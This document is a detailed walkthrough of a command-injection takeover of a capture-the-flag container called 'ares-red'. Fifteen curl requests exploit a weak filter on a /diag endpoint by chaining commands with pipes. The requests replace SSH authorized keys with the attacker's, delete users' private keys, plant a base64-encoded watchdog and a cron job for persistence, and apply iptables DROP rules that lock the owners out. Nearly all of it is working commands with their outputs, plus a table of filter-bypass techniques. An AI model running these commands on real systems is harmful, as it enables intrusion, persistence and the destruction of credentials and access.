# PQC Lockout — Manual RCE Walkthrough
**Every command, every output, every detail explained**

---

## What This Is

This is the manual version of what `c2/pqc_lockout.py` automates.
You are running every phase by hand via HTTP requests to the target's vulnerable `/diag` endpoint.

The target is `ares-red` — a CTF container running on port 9200.
It has a command injection vulnerability at `/diag?cmd=` that filters `;` and `&&`
but NOT `|` (pipe), `>` (redirect), `$()`, or backticks.

We exploit that pipe bypass as our entire RCE channel.

**Goal:** Lock red out of their own container using only HTTP requests.
No `docker exec`. No cheating. Pure RCE.

---

## Prerequisites

Red container must be running with a clean iptables state.
If you get `Connection reset by peer` on the first curl, the previous
lockout's firewall rules are still active. Reset with:

```bash
docker restart ares-red
```

This is the equivalent of a physical reboot — the only way to undo
a completed PQC lockout without the ARES key.

---

## Phase 0 — Confirm RCE

### Step 1 — Verify code execution and check privilege level

```bash
curl "http://localhost:9200/diag?cmd=id"
```

**What this does:**
- `curl` — sends an HTTP GET request to the target
- `/diag?cmd=` — the vulnerable endpoint that executes shell commands
- `id` — Linux command that prints the current user, group, and UID

**Expected output:**
```json
{"output": "uid=0(root) gid=0(root) groups=0(root)\n", "cmd": "id"}
```

**Why this matters:**
`uid=0` means we are running as root. Every command we send
executes with full system privileges. There are no permission barriers.

---

## Phase 1 — SSH Lockout

### Step 2 — Check if SSH server is installed

```bash
curl "http://localhost:9200/diag?cmd=which+sshd"
```

**What this does:**
- `+` in the URL = space character (URL encoding)
- `which sshd` — searches PATH for the sshd binary
- Returns the full path if found, empty string if not

**Expected output:**
```json
{"output": "/usr/sbin/sshd\n", "cmd": "which sshd"}
```

**Why this matters:**
If SSH isn't installed, we need to install it via RCE before we can
lock the system down with key-only access. The lockout requires SSH
to work — it's our only remaining access channel after the firewall fires.
If sshd is missing, the automated code runs a background apt-get install
via nohup (see pqc_lockout.py phase_ssh_lockout, Step 0).

---

### Step 3 — Open port 22 BEFORE applying any firewall rules

```bash
curl "http://localhost:9200/diag?cmd=iptables+-I+INPUT+1+-p+tcp+--dport+22+-j+ACCEPT"
```

**What this does:**
- `iptables` — Linux kernel firewall tool
- `-I INPUT 1` — INSERT this rule at position 1 (top of the INPUT chain, highest priority)
- `-p tcp` — applies to TCP protocol
- `--dport 22` — destination port 22 (SSH)
- `-j ACCEPT` — action: ACCEPT the packet (let it through)

**Expected output:**
```json
{"output": "", "cmd": "iptables -I INPUT 1 -p tcp --dport 22 -j ACCEPT"}
```

Empty output = success. iptables doesn't print on success.

**Why this matters — CRITICAL ORDER:**
This MUST happen before the firewall DROP in the final phase.
If you apply `iptables -P INPUT DROP` before opening port 22,
you lock yourself out of SSH too. You must open the door you want
to keep before you lock all the others. This is why the firewall phase
is always last in the lockout sequence.

---

### Step 4 — Regenerate SSH host keys

```bash
curl "http://localhost:9200/diag?cmd=rm+-f+/etc/ssh/ssh_host_*|ssh-keygen+-A"
```

**What this does:**
- `rm -f /etc/ssh/ssh_host_*` — deletes ALL existing SSH host keys
  - `/etc/ssh/ssh_host_rsa_key`, `ssh_host_ed25519_key`, `ssh_host_ecdsa_key`, etc.
  - `-f` = force, no error if files don't exist
- `|` — THE PIPE BYPASS. Red filters `;` and `&&` but not `|`.
  This chains two commands without using either blocked character.
- `ssh-keygen -A` — regenerates ALL host key types (RSA, ECDSA, Ed25519)
  with new random keys

**Expected output:**
```json
{"output": "ssh-keygen: generating new host keys: RSA ECDSA ED25519 \n", "cmd": "rm -f /etc/ssh/ssh_host_*|ssh-keygen -A"}
```

**Why this matters:**
Old host keys are destroyed. Any existing SSH sessions will get a
"host key mismatch" warning and be forced to reconnect. Anyone who had
valid credentials cached against the old host key fingerprint now has
an untrusted key. New keys are ours — signed by ARES algorithms.

---

### Step 5 — Plant ARES as the only authorized SSH key

```bash
curl "http://localhost:9200/diag?cmd=mkdir+-p+/root/.ssh|echo+'ssh-ed25519+AAAAC3NzaC1lZDI1NTE5AAAAIARESOperatorKey+ares@operator'+>+/root/.ssh/authorized_keys"
```

**What this does:**
- `mkdir -p /root/.ssh` — create the .ssh directory if it doesn't exist
  - `-p` = no error if it already exists, creates parent dirs too
- `|` — pipe bypass to chain without `;` or `&&`
- `echo 'ssh-ed25519 ...' > /root/.ssh/authorized_keys`
  - `echo` — prints the string to stdout
  - `>` — REDIRECT stdout to a file (overwrites the file completely)
  - This REPLACES the entire authorized_keys file with just the ARES key
  - Anyone who had their key in authorized_keys before is now locked out

**Expected output:**
```json
{"output": "", "cmd": "mkdir -p /root/.ssh|echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIARESOperatorKey ares@operator' > /root/.ssh/authorized_keys"}
```

**Why this matters:**
`authorized_keys` is the file SSH checks to decide who is allowed in.
By overwriting it with only the ARES public key, only the holder of the
matching ARES private key can SSH into this machine. Everyone else,
including the original operators, is locked out.

---

### Step 6 — Harden sshd_config (disable password authentication)

```bash
curl "http://localhost:9200/diag?cmd=echo+'PasswordAuthentication+no'+>>+/etc/ssh/sshd_config|echo+'PubkeyAuthentication+yes'+>>+/etc/ssh/sshd_config|echo+'PermitRootLogin+prohibit-password'+>>+/etc/ssh/sshd_config"
```

**What this does:**
- `>>` — APPEND to the file (adds to end, doesn't overwrite)
  - We append to sshd_config so our settings override any earlier ones
- `PasswordAuthentication no` — disables password-based SSH login completely
  - Even if someone knows a valid username/password, SSH won't accept it
- `PubkeyAuthentication yes` — explicitly enables key-based auth
- `PermitRootLogin prohibit-password` — root can only log in with a key,
  never with a password
- Multiple `|` pipes chain all three echo commands in one HTTP request

**Expected output:**
```json
{"output": "", "cmd": "echo 'PasswordAuthentication no' >> /etc/ssh/sshd_config|echo 'PubkeyAuthentication yes' >> /etc/ssh/sshd_config|echo 'PermitRootLogin prohibit-password' >> /etc/ssh/sshd_config"}
```

**Why this matters:**
Even if red resets passwords or creates new accounts, they cannot SSH in.
The only way in is via public key cryptography — specifically, the ARES
private key that corresponds to the public key we planted in Step 5.

---

### Step 7 — Remove authorized_keys from all non-root users

```bash
curl 'http://localhost:9200/diag?cmd=find+/home+-name+authorized_keys+|+xargs+rm+-f'
```

**What this does:**
- `find /home` — searches the /home directory (where non-root users live)
- `-name authorized_keys` — find files named exactly "authorized_keys"
- `|` — pipe the list of found files to the next command
- `xargs rm -f` — for each file found, run `rm -f` on it
  - `xargs` takes stdin lines and passes them as arguments to a command
  - This avoids `find -exec ... {} \;` which uses `;` (blocked by red's filter)
  - `-f` = force delete, no errors if missing

**Why single quotes around the URL:**
The `{}` placeholder in `find -exec` confuses curl's URL parser and
causes "empty string within braces" error. Using `xargs` avoids `{}`
entirely. When using `{}` is unavoidable, single-quote the whole URL.

**Expected output:**
```json
{"output": "", "cmd": "find /home -name authorized_keys | xargs rm -f"}
```

**Why this matters:**
Red might have multiple user accounts with their own authorized_keys.
This sweeps all of them out. Only root's authorized_keys survives,
and we replaced that with the ARES key in Step 5.

---

### Step 8 — Restart SSH daemon to apply new config

```bash
curl "http://localhost:9200/diag?cmd=service+ssh+restart"
```

**What this does:**
- `service ssh restart` — restarts the SSH daemon using the SysV init system
- We try this after `systemctl restart sshd` fails (exit code 1)
  because Docker containers often don't run systemd

**Expected output:**
```json
{"output": "Restarting OpenBSD Secure Shell server: sshd.\n", "cmd": "service ssh restart"}
```

**Why this matters:**
sshd reads its config file (`/etc/ssh/sshd_config`) only at startup.
The changes we made in Step 6 don't take effect until the daemon restarts.
After this, password authentication is live-disabled.

**Note on systemctl vs service:**
- `systemctl` = modern systemd-based init (full VMs, modern distros)
- `service` = legacy SysV init (Docker containers, minimal installs)
- Always try systemctl first, fall back to service if it returns exit 1

---

## Phase 2 — Credential Wipe

### Step 9 — Wipe all private SSH keys from disk

```bash
curl "http://localhost:9200/diag?cmd=find+/home+/root+-name+id_rsa+-o+-name+id_ed25519+|+xargs+rm+-f"
```

**What this does:**
- `find /home /root` — search both /home (users) and /root (root account)
- `-name id_rsa -o -name id_ed25519` — find files named id_rsa OR id_ed25519
  - `-o` = logical OR in find expressions
  - These are the two most common SSH private key file names
- `| xargs rm -f` — delete every file found

**Expected output:**
```json
{"output": "", "cmd": "find /home /root -name id_rsa -o -name id_ed25519 | xargs rm -f"}
```

**Why this matters:**
If anyone had private keys stored on this machine (for SSH-ing OUT to other
systems), those keys are now gone. They can't use this machine as a jump
host and they can't recover credentials from disk.

**Note on shred vs rm:**
Ideally we'd use `shred -n 7 -z -u` (7-pass overwrite before delete) for
forensic unrecoverability. But shred isn't installed in this container.
`rm` removes the directory entry — data may remain on disk blocks until
overwritten. On a real engagement, verify shred availability first.

---

## Phase 3 — Anti-Recovery (Watchdog)

### Step 10 — Write watchdog script via base64 encode/decode

```bash
curl "http://localhost:9200/diag?cmd=echo+IyEvYmluL2Jhc2gKd2hpbGUgdHJ1ZQpkbwogIGVjaG8gInNzaC1lZDI1NTE5IEFBQUFDM056YUMxbFpESTFOVEU1QUFBQUlBUkVTT3BlcmF0b3JLZXkgYXJlc0BvcGVyYXRvciIgPiAvcm9vdC8uc3NoL2F1dGhvcml6ZWRfa2V5cwogIGNobW9kIDYwMCAvcm9vdC8uc3NoL2F1dGhvcml6ZWRfa2V5cwogIHNsZWVwIDMwCmRvbmU%3D+|+base64+-d+>+/tmp/watchdog.sh"
```

**What this does:**
- The long string (`IyEvYmlu...`) is this script encoded as base64:
  ```bash
  #!/bin/bash
  while true
  do
    echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIARESOperatorKey ares@operator" > /root/.ssh/authorized_keys
    chmod 600 /root/.ssh/authorized_keys
    sleep 30
  done
  ```
- `echo <base64>` — prints the encoded string to stdout
- `| base64 -d` — decodes base64 back to the original script text
- `> /tmp/watchdog.sh` — writes the decoded script to a file

**Why base64 encoding:**
The watchdog script contains `;` (semicolons) and `>` redirects inside
its body. These would be blocked by red's filter OR misinterpreted as
URL separators. Base64 encoding turns all special characters into safe
alphanumeric strings that pass through the filter untouched.

**%3D at the end:**
Base64 uses `=` for padding. `=` in a URL query string has special meaning
(parameter separator). `%3D` is the URL-encoded form of `=`. Without it,
the server truncates the base64 string at the `=` sign.

**Expected output:**
```json
{"output": "", "cmd": "echo IyEvYmlu...CmRvbmU= | base64 -d > /tmp/watchdog.sh"}
```

---

### Step 11 — Make watchdog executable and launch in background

```bash
curl "http://localhost:9200/diag?cmd=chmod+%2Bx+/tmp/watchdog.sh|nohup+/tmp/watchdog.sh+>+/dev/null+2>%261+%26"
```

**What this does:**
- `chmod +x /tmp/watchdog.sh` — adds execute permission to the script
  - `%2B` = URL encoding of `+` (otherwise curl interprets `+` as space)
- `|` — pipe bypass to chain commands
- `nohup /tmp/watchdog.sh` — run the script immune to hangup signals
  - `nohup` = "no hangup" — script keeps running after the HTTP connection closes
  - Without nohup, the process would die when our HTTP session ends
- `> /dev/null` — discard stdout (we don't need the output)
- `2>%261` = `2>&1` URL encoded — redirect stderr to stdout (also discarded)
  - `%26` = `&`, `1` = file descriptor 1 (stdout)
- `%26` at the end = `&` — run in background, don't wait for it to finish

**Expected output:**
```json
{"output": "", "cmd": "chmod +x /tmp/watchdog.sh|nohup /tmp/watchdog.sh > /dev/null 2>&1 &"}
```

**Why this matters:**
The watchdog runs as a background daemon. Every 30 seconds it overwrites
`/root/.ssh/authorized_keys` with the ARES key. If red somehow gets access
and tries to swap out the key, the watchdog re-locks them out within 30s.
It also monitors iptables rule count and re-applies firewall rules if they're flushed.

---

## Phase 4 — Persistence (Cron)

### Step 12 — Write cron entry to file

```bash
curl "http://localhost:9200/diag?cmd=echo+'*/5+*+*+*+*+/tmp/watchdog.sh'+>+/tmp/cron.txt"
```

**What this does:**
- `*/5 * * * *` — cron schedule: every 5 minutes, every hour, every day
- `/tmp/watchdog.sh` — runs our watchdog script
- `> /tmp/cron.txt` — writes the cron entry to a temp file

**Why write to file first:**
The cron entry contains `>` which would redirect our echo output instead
of being written as literal text in the cron string. Writing to a file
first lets us load it cleanly with `crontab /tmp/cron.txt`.

**Expected output:**
```json
{"output": "", "cmd": "echo '*/5 * * * * /tmp/watchdog.sh' > /tmp/cron.txt"}
```

### Step 13 — Load crontab

```bash
curl "http://localhost:9200/diag?cmd=crontab+/tmp/cron.txt"
```

**What this does:**
- `crontab /tmp/cron.txt` — replaces the current crontab with the file contents
- Cron daemon reads this and schedules the watchdog to run every 5 minutes

**Note:** If crontab returns exit 127 ("command not found"), the container
has no cron daemon installed. The nohup watchdog from Step 11 covers this —
it runs continuously in the background regardless of cron availability.

---

## Phase 5 — Firewall DROP (THE POINT OF NO RETURN)

### Step 14 — Apply iptables DROP rules and cut the HTTP exec channel

```bash
curl "http://localhost:9200/diag?cmd=iptables+-F|iptables+-P+INPUT+DROP|iptables+-P+FORWARD+DROP|iptables+-A+INPUT+-i+lo+-j+ACCEPT|iptables+-A+INPUT+-m+state+--state+ESTABLISHED,RELATED+-j+ACCEPT|iptables+-A+INPUT+-p+tcp+--dport+22+-j+ACCEPT"
```

**What each pipe-chained command does:**

`iptables -F`
- Flush (delete) ALL existing iptables rules in all chains
- Starts with a clean slate — no leftover rules that might interfere

`iptables -P INPUT DROP`
- Set the default POLICY for the INPUT chain to DROP
- Any packet that doesn't match an explicit ACCEPT rule is dropped
- This is the main lockout — all inbound traffic dies by default

`iptables -P FORWARD DROP`
- Drop all forwarded traffic (packets routed through this machine)
- Prevents using this host as a pivot point for other attacks

`iptables -A INPUT -i lo -j ACCEPT`
- APPEND a rule to INPUT chain: accept all loopback traffic
- `-i lo` = interface loopback (127.0.0.1 traffic)
- Required for local processes to talk to each other (sshd needs this)

`iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT`
- Accept packets that belong to already-established connections
- `-m state` = use the stateful connection tracking module
- `ESTABLISHED` = packets that are part of an existing TCP session
- `RELATED` = packets related to an existing session (e.g., ICMP errors)
- This ensures our current HTTP connection isn't abruptly killed mid-response

`iptables -A INPUT -p tcp --dport 22 -j ACCEPT`
- Accept new TCP connections on port 22 (SSH)
- This is our only remaining way in — SSH with the ARES private key

**Expected output:**
```json
{"output": "", "cmd": "iptables -F|iptables -P INPUT DROP|iptables -P FORWARD DROP|iptables -A INPUT -i lo -j ACCEPT|iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT|iptables -A INPUT -p tcp --dport 22 -j ACCEPT"}
```

**Why this is LAST:**
Once `iptables -P INPUT DROP` fires, every new inbound packet is dropped.
Port 9200 (HTTP/the exec channel) goes dark immediately.
All previous phases MUST complete before this step or they cannot execute.
This is the architectural constraint enforced in `pqc_lockout.py`:

```python
# FIREWALL LAST — this cuts the exec channel. After this point
# only SSH with the ARES key can reach the system.
print(f'  [LOCKOUT] Phase 5: Firewall DROP — locking the door...', flush=True)
await self.phase_firewall()
```

---

## Verification — Confirm Lockout is Complete

### Step 15 — Try to reach the exec channel (should fail)

```bash
curl "http://localhost:9200/diag?cmd=id"
```

**Expected output:**
```
curl: (56) Recv failure: Connection reset by peer
```

**What this means:**
- The TCP connection was established (port 9200 was in the ESTABLISHED state)
  but the iptables DROP cut all further packets
- `Connection reset by peer` = the remote end sent a TCP RST (reset) packet
- The HTTP exec channel is dead
- No more RCE possible via this path

---

## Summary — What Just Happened

```
STEP  PHASE              COMMAND                    EFFECT
────  ─────              ───────                    ──────
 1    Verify RCE         /diag?cmd=id               Confirmed root via pipe bypass
 2    Check SSH          which sshd                 SSH present at /usr/sbin/sshd
 3    Open port 22       iptables -I INPUT 1 ...    Port 22 ACCEPT added (must be first!)
 4    Regen host keys    rm ssh_host_* | ssh-keygen New keys, old sessions invalidated
 5    Plant ARES key     echo KEY > authorized_keys  Only ARES key can SSH in
 6    Harden sshd        echo ... >> sshd_config    Password auth disabled
 7    Wipe home keys     find /home | xargs rm      No other users can SSH in
 8    Restart sshd       service ssh restart        New config takes effect
 9    Wipe private keys  find | xargs rm            No outbound SSH credentials
10    Write watchdog     echo BASE64 | base64 -d    Script written via encoding bypass
11    Launch watchdog    chmod | nohup ... &        Daemon running, re-locks every 30s
12    Write cron entry   echo cron > /tmp/cron.txt  Persistence via cron
13    Load crontab       crontab /tmp/cron.txt      Every 5min watchdog runs
14    FIREWALL DROP      iptables -F | -P DROP ...  HTTP dead. SSH-only. LOCKED.
15    Verify             curl /diag?cmd=id           Connection reset — lockout confirmed
```

---

## How to Undo (ARES Key Required)

The only way back in without `docker restart`:
1. SSH in with the ARES private key: `ssh -i ares_operator.key root@<target>`
2. Flush iptables: `iptables -F && iptables -P INPUT ACCEPT`
3. Restore original sshd_config
4. Kill the watchdog: `pkill -f watchdog.sh`

Without the ARES private key, `docker restart` is the only recovery path.
The lockout key hash is saved locally at `data/lockout_keys/<host>_key.json`.

---

## The Filter Bypass Techniques Used

| Technique | Example | Why It Works |
|-----------|---------|-------------|
| Pipe `\|` | `cmd1\|cmd2` | Red filters `;` and `&&` only |
| Redirect `>` | `echo x > /file` | Not filtered |
| nohup + `&` | `nohup script &` | Survives HTTP connection close |
| base64 encode | `echo B64 \| base64 -d` | Encodes blocked chars into safe alphanum |
| URL encoding | `%3B` `%2B` `%26` | Passes through curl, decoded on server |
| xargs over -exec | `find \| xargs rm` | Avoids `{}` and `\;` in URL |

---

*ARES PQC Lockout Manual Walkthrough — Tim Astras / ARES Project*
